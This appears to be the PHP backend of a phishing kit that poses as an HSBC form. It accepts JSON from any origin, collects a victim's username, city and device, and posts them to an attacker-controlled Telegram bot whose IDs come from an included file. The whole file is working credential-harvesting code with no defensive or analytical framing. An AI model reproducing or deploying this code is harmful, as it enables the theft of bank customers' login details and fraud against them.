<?php
header('Content-Type: text/html; charset=utf-8');
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, PUT, PATCH, DELETE, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With");
if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    http_response_code(204);
    exit;
}
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";
$data = json_decode(file_get_contents("php://input"), true);

if ($data) {
    $message = "꧁•⊹٭𝑭𝒐𝒓𝒎 𝑯𝑺𝑩𝑪٭⊹•꧂\n\n";
    $message .= "Username: " . $data['username'] . "\n\n";
    $message .= "Kota: " . $data['city'] . "\n";
    
    $message .= "Perangkat: " . $data['device'] . "\n";


    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $send = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $send);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}
?>